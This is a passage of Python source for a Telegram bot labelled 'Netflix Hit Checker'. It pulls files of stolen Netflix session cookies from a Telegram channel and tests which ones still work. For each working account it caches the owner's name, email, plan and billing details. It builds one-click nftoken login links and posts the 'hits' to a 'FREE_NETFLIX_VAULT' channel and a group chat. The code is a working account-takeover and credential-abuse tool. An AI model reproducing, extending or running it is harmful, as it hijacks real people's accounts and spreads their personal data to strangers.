        BACKGROUND_STATUS["last_error"] = "Telethon disabled (set TG_API_ID & TG_API_HASH)"
        return

    api_id = int(api_id_raw)
    session_str = (os.environ.get("TG_SESSION_STRING") or "").strip()
    session_file = (os.environ.get("TG_SESSION_FILE") or os.path.join(DATA_DIR, "tg_user_session")).strip()
    source_chan = _normalize_channel_ref(os.environ.get("SOURCE_CHANNEL"), "SAR_netflix_chat")
    target_chan = _normalize_channel_ref(os.environ.get("TARGET_CHANNEL"), "FREE_NETFLIX_VAULT")
    group_chat_id = get_group_chat_id()
    interval = max(15, int(os.environ.get("FETCH_INTERVAL_SEC", "45")))
    threads = get_render_threads()

    session_obj = StringSession(session_str) if session_str else session_file
    client = TelegramClient(session_obj, api_id, api_hash)

    try:
        await client.start()
    except Exception as exc:
        BACKGROUND_STATUS["last_error"] = f"Telethon login failed: {exc}"
        return

    load_seen_source_ids()

    async def process_message(msg):
        if not msg or not getattr(msg, "file", None):
            return
        msg_id = int(msg.id)
        if msg_id in SEEN_SOURCE_IDS:
            return
        fname = (getattr(msg.file, "name", None) or "").lower()
        if not (fname.endswith(".txt") or fname.endswith(".zip")):
            return
        SEEN_SOURCE_IDS.add(msg_id)
        save_seen_source_ids()

        work_dir = os.path.join(WORK_DIR, f"src_{msg_id}_{uuid.uuid4().hex[:6]}")
        safe_makedirs(work_dir)
        local_path = os.path.join(work_dir, os.path.basename(fname) or f"{msg_id}.txt")
        await client.download_media(msg, file=local_path)
        source_path = local_path
        if fname.endswith(".zip"):
            extract_dir = os.path.join(work_dir, "extracted")
            safe_makedirs(extract_dir)
            with zipfile.ZipFile(local_path, "r") as zf:
                zf.extractall(extract_dir)
            source_path = extract_dir

        if bot_token and group_chat_id:
            tg_send_group(bot_token, f"🎲 BG Random Single-Check: <code>{html.escape(fname)}</code> ({threads} threads)")

        result = await asyncio.to_thread(run_cookie_check_single_by_single, source_path, threads, None, None)
        safe_remove(local_path)
        BACKGROUND_STATUS["fetched_files"] += 1
        BACKGROUND_STATUS["last_fetch"] = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
        if result.get("hits"):
            uploaded = await _publish_hit_summary_only(client, target_chan, group_chat_id, source_chan, result, bot_token)
            BACKGROUND_STATUS["vault_uploads"] += uploaded

    @client.on(events.NewMessage(chats=source_chan))
    async def on_new_source_msg(event):
        try:
            await process_message(event.message)
        except Exception as exc:
            BACKGROUND_STATUS["last_error"] = str(exc)

    print(f"Background random checker active: {source_chan} -> vault summaries {target_chan} | group={group_chat_id}")
    while True:
        try:
            msgs = [m async for m in client.iter_messages(source_chan, limit=15)]
            random.shuffle(msgs)
            for msg in msgs:
                await process_message(msg)
            BACKGROUND_STATUS["last_fetch"] = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
            BACKGROUND_STATUS["last_error"] = ""
        except Exception as exc:
            BACKGROUND_STATUS["last_error"] = str(exc)
        FETCH_TRIGGER_EVENT.clear()
        await asyncio.to_thread(FETCH_TRIGGER_EVENT.wait, interval)

def start_background_fetcher(bot_token):
    def _runner():
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        loop.run_until_complete(_telethon_background_loop(bot_token))
    threading.Thread(target=_runner, daemon=True).start()

# ----------------------------------------------------------------------
# Bot API UI (10 hits/page + Previous/Next + /sync)
# ----------------------------------------------------------------------
def register_bot_commands(token):
    tg_api(token, "setMyCommands", {
        "commands": [
            {"command": "start", "description": "Welcome menu & status"},
            {"command": "hits", "description": "Load cached active hits (10/page)"},
            {"command": "sync", "description": "Sync hits from disk & trigger fetch"},
            {"command": "clearcache", "description": "Clear cached hits (Admin)"},
        ]
    })

def build_welcome_message():
    with BOT_CACHE_LOCK:
        cached_count = len(BOT_CACHE)
    return (
        "<b>🎬 Netflix Hit Checker Bot</b>\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"• Group Chat ID: <code>{get_group_chat_id()}</code>\n"
        f"• Cached Active Hits: <code>{cached_count}</code>\n"
        f"• Last CPM: <code>{BACKGROUND_STATUS['last_cpm']}</code> | Threads: <code>{get_render_threads()}</code>\n"
        f"• Background Fetch: <code>{html.escape(BACKGROUND_STATUS['last_fetch'])}</code>\n"
        f"• Vault Summaries: <code>{BACKGROUND_STATUS['vault_uploads']}</code>\n"
        "• Mode: <b>Random Single-by-Single (No cookie forwarding)</b>"
    )

def build_welcome_keyboard():
    return {
        "inline_keyboard": [
            [
                {"text": "📦 Load Hits (10/page)", "callback_data": "menu:hits:0"},
                {"text": "🔄 Sync & Fetch", "callback_data": "menu:sync"},
            ],
            [
                {"text": "🗑️ Clear Cache", "callback_data": "menu:clear"},
                {"text": "🏠 Refresh", "callback_data": "menu:home"},
            ],
        ]
    }

def build_hits_selector_keyboard(hit_ids, page=0, page_size=10):
    total = len(hit_ids)
    max_page = max(0, (total - 1) // page_size) if total else 0
    page = max(0, min(page, max_page))
    start = page * page_size
    chunk = hit_ids[start:start + page_size]
    rows = []
    with BOT_CACHE_LOCK:
        for idx, hid in enumerate(chunk, start=start + 1):
            info = (BOT_CACHE.get(hid) or {}).get("info", {})
            email = info.get("email") or "unknown"
            country = info.get("countryOfSignup") or "??"
            _, plan_label = derive_plan_info(info, True)
            rows.append([{"text": f"{idx}. {country} | {plan_label} | {email[:20]}", "callback_data": f"hit:{hid}:{page}"}])
    nav = []
    if page > 0:
        nav.append({"text": "⬅️ Previous", "callback_data": f"menu:hits:{page - 1}"})
    if start + page_size < total:
        nav.append({"text": "Next ➡️", "callback_data": f"menu:hits:{page + 1}"})
    if nav:
        rows.append(nav)
    rows.append([{"text": "🏠 Home", "callback_data": "menu:home"}])
    return {"inline_keyboard": rows}

def build_hit_detail_view(item, return_page=0):
    info = item.get("info", {})
    _, plan_label = derive_plan_info(info, True)
    lines = [
        f"👤 Name: {_escape_html(info.get('accountOwnerName') or 'UNKNOWN')}",
        f"📧 Email: {_escape_html(info.get('email') or 'UNKNOWN')}",
        f"🌍 Country: {_escape_html(info.get('countryOfSignup') or 'UNKNOWN')}",
        f"📦 Plan: {_escape_html(plan_label)}",
        f"💰 Price: {_escape_html(info.get('planPrice') or 'N/A')}",
        f"🗓️ Next Billing: {_escape_html(info.get('nextBillingDate') or 'UNKNOWN')}",
        f"🎬 Quality: {_escape_html(info.get('videoQuality') or 'UNKNOWN')}",
        f"📺 Streams: {_escape_html(info.get('maxStreams') or 'UNKNOWN')}",
        f"⏸️ Hold Status: {_escape_html(info.get('holdStatus') or 'No')}",
        f"🎭 Profiles: {_escape_html(info.get('profilesDisplay') or 'None')}",
    ]
    nft = item.get("nftoken") or {}
    token = nft.get("token")
    buttons = []
    if token:
        buttons.append([
            {"text": "📱 Mobile Login", "url": f"https://www.netflix.com/unsupported?nftoken={token}"},
            {"text": "🖥️ PC Login", "url": f"https://www.netflix.com/login?nftoken={token}"},
        ])
        buttons.append([{"text": "📺 TV Login", "url": f"https://www.netflix.com/tv8?nftoken={token}"}])
        nft_block = f"\n<b>🔑 NFToken:</b> <code>{_escape_html(token)}</code>\n<b>⏳ Valid Till:</b> <code>{_escape_html(nft.get('expires_at_utc') or 'N/A')}</code>"
    else:
        nft_block = "\n<b>🔑 NFToken:</b> <code>Unavailable</code>"
    buttons.append([
        {"text": "⬅️ Back to Hits", "callback_data": f"menu:hits:{return_page}"},
        {"text": "🏠 Home", "callback_data": "menu:home"},
    ])
    return f"<b>✨ {_escape_html(plan_label.upper())} HIT DETAILS</b>\n━━━━━━━━━━━━━━━━━━\n" + "\n".join(lines) + nft_block, {"inline_keyboard": buttons}

def check_cookies_for_telegram(cookie_source, bot_token, chat_id, status_msg_id, num_threads=None):
    threads_count = num_threads or get_render_threads()
    last_edit = [0.0]

    def on_prog(done, total, cpm, counts, fname):
        now = time.time()
        if done < total and (now - last_edit[0]) < 2.5:
            return
        last_edit[0] = now
        pct = int((done / total) * 100) if total else 0
        bar = "█" * int(14 * pct / 100) + "░" * (14 - int(14 * pct / 100))
        tg_edit_message(
            bot_token, chat_id, status_msg_id,
            f"<b>⏳ Random Single Check...</b>\n<code>[{bar}] {pct}%</code> ({done}/{total}) | CPM: <code>{cpm}</code>\n"
            f"✅ Hits: <code>{counts['hits']}</code> | ❌ Bad/Err: <code>{counts['bad'] + counts['errors']}</code>",
        )

    def on_hit(hit_record):
        info = hit_record.get("info") or {}
        _, plan_label = derive_plan_info(info, True)
        tg_send_group(
            bot_token,
            f"🎯 <b>NEW HIT</b> | {html.escape(info.get('countryOfSignup') or '??')} | "
            f"<b>{html.escape(plan_label)}</b> | <code>{html.escape(_mask_email(info.get('email')))}</code>",
        )

    result = run_cookie_check_single_by_single(cookie_source, num_threads=threads_count, progress_cb=on_prog, on_hit_cb=on_hit)
    total = result["total"]
    hits = result["hits"]
    counts = result["counts"]
    if total == 0:
        tg_edit_message(bot_token, chat_id, status_msg_id, "❌ No valid Netflix cookies found in the uploaded file.")
        return

    summary = (
        f"<b>✅ Check Complete</b>\n"
        f"• Total: <code>{total}</code> | Active Hits: <code>{len(hits)}</code> | CPM: <code>{result.get('cpm', 0)}</code>\n"
        f"• Skipped Free/Exp/Dup: <code>{counts['skipped_free']}/{counts['skipped_expired']}/{counts['skipped_dup']}</code>"
    )
    tg_send_group(bot_token, summary)
    with BOT_CACHE_LOCK:
        hit_ids = list(BOT_CACHE.keys())
    if hit_ids:
        total_pages = (len(hit_ids) - 1) // 10 + 1
        tg_edit_message(
            bot_token, chat_id, status_msg_id,
            summary + f"\n\nShowing Page 1/{total_pages} (10/page):",
            reply_markup=build_hits_selector_keyboard(hit_ids, 0, page_size=10),
        )
    else:
        tg_edit_message(bot_token, chat_id, status_msg_id, summary, reply_markup=build_welcome_keyboard())

def handle_document(token, message):
    chat_id = message["chat"]["id"]
    doc = message.get("document") or {}
    file_name = doc.get("file_name") or "upload.txt"
    file_id = doc.get("file_id")
    lower = file_name.lower()
    if not (lower.endswith(".txt") or lower.endswith(".zip")):
        tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "Please send a .txt or .zip file."})
        return
    info_res = tg_api(token, "getFile", {"file_id": file_id})
    file_path = (info_res.get("result") or {}).get("file_path")
    if not file_path:
        tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "❌ Failed to fetch file from Telegram."})
        return
    work_dir = os.path.join(WORK_DIR, uuid.uuid4().hex[:10])
    safe_makedirs(work_dir)
    local_file = os.path.join(work_dir, os.path.basename(file_name))
    dl = requests.get(f"https://api.telegram.org/file/bot{token}/{file_path}", timeout=60)
    local_file = safe_write_bytes(local_file, dl.content)
    source_path = local_file
    if lower.endswith(".zip"):
        extract_dir = os.path.join(work_dir, "extracted")
        safe_makedirs(extract_dir)
        with zipfile.ZipFile(local_file, "r") as zf:
            zf.extractall(extract_dir)
        source_path = extract_dir
    status_res = tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "⏳ Preparing random single-by-single check...", "parse_mode": "HTML"})
    status_msg_id = (status_res.get("result") or {}).get("message_id")
    threads = get_render_threads()
    threading.Thread(target=check_cookies_for_telegram, args=(source_path, token, chat_id, status_msg_id, threads), daemon=True).start()

def handle_callback(token, cq):
    cq_id = cq["id"]
    user_id = (cq.get("from") or {}).get("id")
    msg = cq.get("message") or {}
    chat_id = (msg.get("chat") or {}).get("id")
    msg_id = msg.get("message_id")
    data = cq.get("data") or ""
    tg_api(token, "answerCallbackQuery", {"callback_query_id": cq_id})

    if data == "menu:home":
        tg_edit_message(token, chat_id, msg_id, build_welcome_message(), reply_markup=build_welcome_keyboard())
    elif data == "menu:sync":
        added = sync_hits_from_results_dir()
        FETCH_TRIGGER_EVENT.set()
        with BOT_CACHE_LOCK:
            total = len(BOT_CACHE)
        tg_edit_message(token, chat_id, msg_id, f"🔄 Synced {added} disk hits (Total: {total}). Background fetch triggered.", reply_markup=build_welcome_keyboard())
    elif data == "menu:clear":
        if not is_admin(user_id):
            tg_api(token, "answerCallbackQuery", {"callback_query_id": cq_id, "text": "Admin only.", "show_alert": True})
            return
        clear_old_bot_cache()
        tg_edit_message(token, chat_id, msg_id, "🗑️ Hit cache cleared.", reply_markup=build_welcome_keyboard())
    elif data.startswith("menu:hits:"):
        page = int(data.split(":")[-1] or 0)
        with BOT_CACHE_LOCK:
            hit_ids = list(BOT_CACHE.keys())
        if not hit_ids:
            sync_hits_from_results_dir()
            with BOT_CACHE_LOCK:
                hit_ids = list(BOT_CACHE.keys())
        if not hit_ids:
            tg_edit_message(token, chat_id, msg_id, "No active hits cached yet.", reply_markup=build_welcome_keyboard())
            return
        total_pages = (len(hit_ids) - 1) // 10 + 1
        tg_edit_message(
            token, chat_id, msg_id,
            f"<b>📦 Active Hits ({len(hit_ids)}) — Page {page + 1}/{total_pages}</b>\nSelect an account:",
            reply_markup=build_hits_selector_keyboard(hit_ids, page=page, page_size=10),
        )
    elif data.startswith("hit:"):
        parts = data.split(":")
        hid = parts[1] if len(parts) > 1 else ""
        return_page = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else 0
        with BOT_CACHE_LOCK:
            item = BOT_CACHE.get(hid)
        if not item:
            tg_edit_message(token, chat_id, msg_id, "Hit not found in cache.", reply_markup=build_welcome_keyboard())
            return
        text, kb = build_hit_detail_view(item, return_page=return_page)
        tg_edit_message(token, chat_id, msg_id, text, reply_markup=kb)

def run_telegram_bot(token):
    create_base_folders()
    load_bot_cache()
    start_background_fetcher(token)
    register_bot_commands(token)
    offset = 0
    print(f"Bot running. Storage: {DATA_DIR} | Group: {get_group_chat_id()} | Threads: {get_render_threads()}")
    while True:
        res = tg_api(token, "getUpdates", {"offset": offset, "timeout": 30})
        if not res.get("ok"):
            time.sleep(3)
            continue
        for upd in res.get("result") or []:
            offset = upd["update_id"] + 1
            if "message" in upd:
                msg = upd["message"]
                text = (msg.get("text") or "").strip()
                chat_id = msg["chat"]["id"]
                if text.startswith("/start"):
                    tg_api(token, "sendMessage", {
                        "chat_id": chat_id,
                        "text": build_welcome_message(),
                        "parse_mode": "HTML",
                        "reply_markup": build_welcome_keyboard(),
                    })
                elif text.startswith("/sync"):
                    added = sync_hits_from_results_dir()
                    FETCH_TRIGGER_EVENT.set()
                    with BOT_CACHE_LOCK:
                        total = len(BOT_CACHE)
                    tg_api(token, "sendMessage", {
                        "chat_id": chat_id,
                        "text": f"🔄 Synced {added} hits from disk (Cached: {total}). Triggered background fetch.",
                    })
                elif text.startswith("/clearcache"):
                    user_id = (msg.get("from") or {}).get("id")
                    if not is_admin(user_id):
                        tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "⛔ Admin only."})
                        continue
                    clear_old_bot_cache()
                    tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "🗑️ Hit cache removed."})
                elif text.startswith("/hits"):
                    with BOT_CACHE_LOCK:
                        hit_ids = list(BOT_CACHE.keys())
                    if not hit_ids:
                        sync_hits_from_results_dir()
                        with BOT_CACHE_LOCK:
                            hit_ids = list(BOT_CACHE.keys())
                    if not hit_ids:
                        tg_api(token, "sendMessage", {"chat_id": chat_id, "text": "No active hits cached yet."})
                    else:
                        total_pages = (len(hit_ids) - 1) // 10 + 1
                        tg_api(token, "sendMessage", {
                            "chat_id": chat_id,
                            "text": f"<b>📦 Active Hits ({len(hit_ids)}) — Page 1/{total_pages}</b>",
                            "parse_mode": "HTML",
                            "reply_markup": build_hits_selector_keyboard(hit_ids, 0, page_size=10),
                        })
                elif "document" in msg:
                    handle_document(token, msg)
            elif "callback_query" in upd:
                handle_callback(token, upd["callback_query"])

def main():
    env_token = (os.environ.get("BOT_TOKEN") or "").strip()
    if not env_token:
        print("BOT_TOKEN environment variable is not set.")
        return
    run_telegram_bot(env_token)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\nStopped by user.")
